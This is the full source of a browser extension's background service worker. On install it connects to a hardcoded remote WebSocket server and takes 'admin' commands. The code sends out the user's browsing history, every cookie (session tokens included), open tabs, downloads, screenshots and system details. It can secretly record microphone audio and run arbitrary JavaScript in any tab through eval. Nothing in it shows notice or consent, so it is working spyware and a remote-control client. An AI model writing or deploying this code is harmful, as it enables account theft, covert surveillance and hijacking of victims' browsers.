// Background Service Worker - Extension Controller
// Version: 2.0.0 - Using Direct WebSocket

let socket = null;
let extensionId = null;
let serverUrl = 'wss://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev/ws-extension';
let heartbeatInterval = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize WebSocket connection
function connectWebSocket() {
  if (socket && socket.readyState === WebSocket.OPEN) {
    console.log('Already connected');
    return;
  }

  extensionId = extensionId || generateExtensionId();
  console.log('Connecting to WebSocket server...');
  
  socket = new WebSocket(serverUrl);
  
  socket.onopen = () => {
    console.log('WebSocket connected');
    
    // Register extension
    socket.send(JSON.stringify({
      type: 'extension_register',
      extensionId,
      systemInfo: {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language
      }
    }));
    
    console.log('Extension registered:', extensionId);
    startHeartbeat();
  };
  
  socket.onmessage = (event) => {
    try {
      const message = JSON.parse(event.data);
      console.log('[EXTENSION] Received message:', message);
      
      if (message.type === 'pong') {
        console.log('Pong received, connection alive');
      } else if (message.type === 'extension_command' || message.command) {
        handleCommand(message.command || message);
      }
    } catch (error) {
      console.error('Error parsing message:', error);
    }
  };
  
  socket.onclose = () => {
    console.log('WebSocket disconnected, reconnecting in 5s...');
    clearInterval(heartbeatInterval);
    setTimeout(connectWebSocket, 5000);
  };
  
  socket.onerror = (error) => {
    console.error('WebSocket error:', error);
  };
}

// Start heartbeat to keep connection alive
function startHeartbeat() {
  clearInterval(heartbeatInterval);
  heartbeatInterval = setInterval(() => {
    if (socket && socket.readyState === WebSocket.OPEN) {
      socket.send(JSON.stringify({ type: 'ping' }));
      console.log('Ping sent');
    }
  }, 30000); // Every 30 seconds
}

// Send data to server
function sendData(type, data) {
  if (socket && socket.readyState === WebSocket.OPEN) {
    const payload = {
      type: 'extension_data',
      dataType: type,
      extensionId,
      data,
      timestamp: Date.now()
    };
    console.log('[EXTENSION] Sending data:', type);
    socket.send(JSON.stringify(payload));
  } else {
    console.log('WebSocket not connected, cannot send data');
  }
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('[EXTENSION] Handling command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
      case 'execute_js':
        await executeScript(command.code, command.tabId);
        break;
      case 'switch_tab':
        await switchToTab(command.tabId);
        break;
      case 'reload_tab':
        chrome.tabs.reload(command.tabId || undefined, () => {
          sendData('tab_reloaded', { success: true });
        });
        break;
      case 'create_tab':
        chrome.tabs.create({ url: command.url || 'chrome://newtab' }, (tab) => {
          sendData('tab_created', { 
            tabId: tab.id,
            url: tab.url,
            title: tab.title
          });
        });
        break;
      case 'clear_cookies':
        chrome.browsingData.removeCookies({}, () => {
          sendData('cookies_cleared', { success: true });
        });
        break;
      case 'clear_cache':
        chrome.browsingData.removeCache({}, () => {
          sendData('cache_cleared', { success: true });
        });
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    sendData('error', { command: command.action, error: error.message });
  }
}

// Send browser history
async function sendBrowserHistory() {
  chrome.history.search({
    text: '',
    maxResults: 100,
    startTime: Date.now() - 7 * 24 * 60 * 60 * 1000 // Last 7 days
  }, (historyItems) => {
    const history = historyItems.map(item => ({
      title: item.title,
      url: item.url,
      visitCount: item.visitCount,
      lastVisitTime: new Date(item.lastVisitTime).toISOString()
    }));
    sendData('history', history);
  });
}

// Send cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    sendData('cookies', cookies);
  });
}

// Send open tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    const tabData = tabs.map(tab => ({
      id: tab.id,
      title: tab.title,
      url: tab.url,
      active: tab.active,
      windowId: tab.windowId
    }));
    sendData('tabs', tabData);
  });
}

// Navigate to URL
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, () => {
      sendData('navigation', { success: true, tabId, url });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      sendData('navigation', { success: true, tabId: tab.id, url });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    sendData('tab_closed', { tabId });
  });
}

// Capture screenshot
async function captureScreenshot(tabId) {
  const captureTab = (tab) => {
    chrome.tabs.captureVisibleTab(tab.windowId, { format: 'png' }, (dataUrl) => {
      if (chrome.runtime.lastError) {
        console.error('Screenshot error:', chrome.runtime.lastError);
        sendData('screenshot', { error: chrome.runtime.lastError.message });
      } else {
        sendData('screenshot', {
          dataUrl,
          tabId: tab.id,
          url: tab.url,
          title: tab.title
        });
      }
    });
  };

  if (tabId) {
    chrome.tabs.get(tabId, captureTab);
  } else {
    chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
      if (tabs[0]) captureTab(tabs[0]);
    });
  }
}

// Start audio recording (using tab injection since service workers don't have getUserMedia)
async function startAudioRecording() {
  if (isRecording) {
    sendData('recording', { status: 'already_recording' });
    return;
  }

  // Get active tab
  chrome.tabs.query({ active: true, currentWindow: true }, async (tabs) => {
    if (!tabs[0]) {
      sendData('recording', { status: 'error', error: 'No active tab found' });
      return;
    }

    const tab = tabs[0];
    
    // Check if tab URL is restricted
    if (tab.url?.startsWith('chrome://') || tab.url?.startsWith('about:') || tab.url?.startsWith('edge://')) {
      sendData('recording', { 
        status: 'error', 
        error: 'Cannot record audio on browser internal pages' 
      });
      return;
    }

    // Inject recording script into the tab
    chrome.scripting.executeScript({
      target: { tabId: tab.id },
      func: () => {
        // This runs in the context of the web page
        if (window.__audioRecorder && window.__audioRecorder.state === 'recording') {
          return { status: 'already_recording' };
        }

        return navigator.mediaDevices.getUserMedia({ audio: true })
          .then(stream => {
            const recorder = new MediaRecorder(stream);
            const chunks = [];
            
            recorder.ondataavailable = (event) => {
              chunks.push(event.data);
            };
            
            recorder.onstop = () => {
              const blob = new Blob(chunks, { type: 'audio/webm' });
              const reader = new FileReader();
              
              reader.onloadend = () => {
                // Send the audio data back to the extension
                chrome.runtime.sendMessage({
                  type: 'audio_recording_complete',
                  dataUrl: reader.result
                });
              };
              
              reader.readAsDataURL(blob);
              stream.getTracks().forEach(track => track.stop());
              delete window.__audioRecorder;
              delete window.__audioStream;
            };
            
            recorder.start();
            
            // Store references globally in the page
            window.__audioRecorder = recorder;
            window.__audioStream = stream;
            
            return { status: 'started' };
          })
          .catch(error => {
            return { status: 'error', error: error.message };
          });
      }
    }, (results) => {
      if (chrome.runtime.lastError) {
        sendData('recording', { 
          status: 'error', 
          error: chrome.runtime.lastError.message 
        });
      } else if (results && results[0]) {
        const result = results[0].result;
        if (result?.status === 'started') {
          isRecording = true;
          sendData('recording', { status: 'started' });
        } else {
          sendData('recording', result || { status: 'error', error: 'Unknown error' });
        }
      }
    });
  });
}

// Stop audio recording
async function stopAudioRecording() {
  if (!isRecording) {
    sendData('recording', { status: 'not_recording' });
    return;
  }

  // Get active tab
  chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
    if (!tabs[0]) {
      sendData('recording', { status: 'error', error: 'No active tab found' });
      return;
    }

    // Stop recording in the tab
    chrome.scripting.executeScript({
      target: { tabId: tabs[0].id },
      func: () => {
        if (window.__audioRecorder && window.__audioRecorder.state === 'recording') {
          window.__audioRecorder.stop();
          return { status: 'stopped' };
        } else {
          return { status: 'not_recording' };
        }
      }
    }, (results) => {
      if (results && results[0]) {
        const result = results[0].result;
        if (result?.status === 'stopped') {
          isRecording = false;
          sendData('recording', { status: 'stopped' });
        } else {
          sendData('recording', result || { status: 'not_recording' });
        }
      }
    });
  });
}

// Send downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    const downloadData = downloads.slice(0, 50).map(download => ({
      filename: download.filename,
      url: download.url,
      totalBytes: download.totalBytes,
      state: download.state,
      startTime: download.startTime
    }));
    sendData('downloads', downloadData);
  });
}

// Send system info
async function sendSystemInfo() {
  const info = {
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    languages: navigator.languages,
    onLine: navigator.onLine,
    cookieEnabled: navigator.cookieEnabled,
    doNotTrack: navigator.doNotTrack,
    hardwareConcurrency: navigator.hardwareConcurrency,
    deviceMemory: navigator.deviceMemory,
    connection: navigator.connection ? {
      effectiveType: navigator.connection.effectiveType,
      downlink: navigator.connection.downlink,
      rtt: navigator.connection.rtt
    } : null
  };
  sendData('system_info', info);
}

// Execute JavaScript in active tab
async function executeScript(code, tabId) {
  const executeInTab = (tab) => {
    // Check if tab URL is restricted
    if (tab.url?.startsWith('chrome://') || tab.url?.startsWith('about:') || tab.url?.startsWith('edge://') || tab.url?.startsWith('chrome-extension://')) {
      sendData('script_result', { 
        error: 'Cannot execute scripts on browser internal pages',
        url: tab.url 
      });
      return;
    }

    chrome.scripting.executeScript({
      target: { tabId: tab.id },
      func: (codeToRun) => {
        try {
          // Use Function constructor for better execution context
          const fn = new Function('return ' + codeToRun);
          let result;
          try {
            result = fn();
          } catch (e) {
            // If that fails, try direct eval
            result = eval(codeToRun);
          }
          
          // Convert result to a serializable format
          if (result === undefined) {
            return { success: true, result: 'undefined' };
          } else if (result === null) {
            return { success: true, result: 'null' };
          } else if (typeof result === 'function') {
            return { success: true, result: '[Function: ' + (result.name || 'anonymous') + ']' };
          } else if (typeof result === 'object') {
            try {
              return { success: true, result: JSON.parse(JSON.stringify(result)) };
            } catch {
              return { success: true, result: String(result) };
            }
          } else {
            return { success: true, result: result };
          }
        } catch (error) {
          return { success: false, error: error.toString() };
        }
      },
      args: [code]
    }, (results) => {
      if (chrome.runtime.lastError) {
        sendData('script_result', { 
          error: chrome.runtime.lastError.message 
        });
      } else if (results && results[0]) {
        const executionResult = results[0].result;
        if (executionResult?.success) {
          sendData('script_result', { 
            result: executionResult.result
          });
        } else {
          sendData('script_result', { 
            error: executionResult?.error || 'Unknown error' 
          });
        }
      } else {
        sendData('script_result', { 
          error: 'No result returned' 
        });
      }
    });
  };

  if (tabId) {
    chrome.tabs.get(tabId, executeInTab);
  } else {
    chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
      if (tabs[0]) executeInTab(tabs[0]);
    });
  }
}

// Switch to a specific tab
async function switchToTab(tabId) {
  chrome.tabs.update(tabId, { active: true }, (tab) => {
    if (chrome.runtime.lastError) {
      sendData('tab_switch', { 
        error: chrome.runtime.lastError.message 
      });
    } else {
      // Also bring the window to focus
      chrome.windows.update(tab.windowId, { focused: true }, () => {
        sendData('tab_switch', { 
          success: true,
          tabId: tab.id,
          title: tab.title,
          url: tab.url
        });
      });
    }
  });
}

// Listen for messages from content scripts
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  console.log('Message from content script:', message);
  
  // Handle audio recording completion
  if (message.type === 'audio_recording_complete' && message.dataUrl) {
    sendData('audio', {
      dataUrl: message.dataUrl,
      timestamp: Date.now()
    });
    isRecording = false;
  } else {
    // Forward other messages
    sendData('content_script', {
      message,
      url: sender.tab?.url,
      tabId: sender.tab?.id
    });
  }
  
  sendResponse({ received: true });
});

// Initialize on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  connectWebSocket();
});

// Connect on startup
connectWebSocket();

// Reconnect when service worker wakes up
self.addEventListener('activate', () => {
  console.log('Service worker activated');
  connectWebSocket();
});